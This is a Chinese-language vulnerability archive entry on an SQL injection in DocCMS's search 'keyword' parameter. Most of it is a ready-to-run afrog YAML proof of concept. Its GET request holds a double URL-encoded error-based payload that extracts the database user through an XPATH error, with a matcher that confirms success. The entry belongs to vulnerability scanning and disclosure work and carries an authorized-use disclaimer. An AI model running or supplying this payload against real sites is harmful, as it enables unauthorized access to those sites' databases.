---
title: 'doc-cms-keyword-sql-injection: DocCMS keyword SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Doc CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/doc-cms-keyword-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/-XHMITpGcehR1ZOYM6mW9YvlHARo6UlQcf5AxKJbhtdVPu-SBMlJGruDUBwYJk2BSUZ9s0h1FDmsM-L1ITDJotklkiawOPtE7GxFcPtMjPmO
references:
- https://zhuanlan.zhihu.com/p/711790317
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/DocCMS-keyword-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/907.html
- https://cn-sec.com/archives/2123673.html
- https://www.cnblogs.com/xiaozi/p/8723430.html
- https://github.com/MY0723/goby-poc/blob/goby-poc/DocCMS_keyword_SQL_injection_Vulnerability.json
- https://wiki.tntsec.com/docs/bug/cms/DocCMS/DocCMS%E5%AD%98%E5%9C%A8keyword%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://blog.51cto.com/bypass/6631587
---

# doc-cms-keyword-sql-injection: DocCMS keyword SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-XHMITpGcehR1ZOYM6mW9YvlHARo6UlQcf5AxKJbhtdVPu-SBMlJGruDUBwYJk2BSUZ9s0h1FDmsM-L1ITDJotklkiawOPtE7GxFcPtMjPmO) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Doc CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

DocCMS keyword参数存在 SQL注入漏洞，攻击者通过漏洞可以获取数据库信息 app="Doccms"

## PoC

```yaml
id: doc-cms-keyword-sql-injection

info:
  name: DocCMS keyword SQL注入漏洞
  author: daffainfo
  severity: critical
  description: |-
    DocCMS keyword参数存在 SQL注入漏洞，攻击者通过漏洞可以获取数据库信息 app="Doccms"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/DocCMS%20keyword%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: doccms,sql-injection
  created: 2023/08/13

rules:
  r0:
    request:
      method: GET
      path: /search/index.php?keyword=1%25%32%37%25%32%30%25%36%31%25%36%65%25%36%34%25%32%30%25%32%38%25%36%35%25%37%38%25%37%34%25%37%32%25%36%31%25%36%33%25%37%34%25%37%36%25%36%31%25%36%63%25%37%35%25%36%35%25%32%38%25%33%31%25%32%63%25%36%33%25%36%66%25%36%65%25%36%33%25%36%31%25%37%34%25%32%38%25%33%30%25%37%38%25%33%37%25%36%35%25%32%63%25%32%38%25%37%33%25%36%35%25%36%63%25%36%35%25%36%33%25%37%34%25%32%30%25%37%35%25%37%33%25%36%35%25%37%32%25%32%38%25%32%39%25%32%39%25%32%63%25%33%30%25%37%38%25%33%37%25%36%35%25%32%39%25%32%39%25%32%39%25%32%33
    expression: response.status == 200 && response.body.bcontains(b'数据库错误:') && response.body.bcontains(b'XPATH syntax error:')
expression: r0()
```

独立文件：[`pocs/2025/2025_doc-cms-keyword-sql-injection-doccms-keyword-sql注入漏洞.yaml`](../../pocs/2025/2025_doc-cms-keyword-sql-injection-doccms-keyword-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/doc-cms-keyword-sql-injection.yaml
- https://zhuanlan.zhihu.com/p/711790317
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/DocCMS-keyword-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/907.html
- https://cn-sec.com/archives/2123673.html
- https://www.cnblogs.com/xiaozi/p/8723430.html
- https://github.com/MY0723/goby-poc/blob/goby-poc/DocCMS_keyword_SQL_injection_Vulnerability.json
- https://wiki.tntsec.com/docs/bug/cms/DocCMS/DocCMS%E5%AD%98%E5%9C%A8keyword%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://blog.51cto.com/bypass/6631587
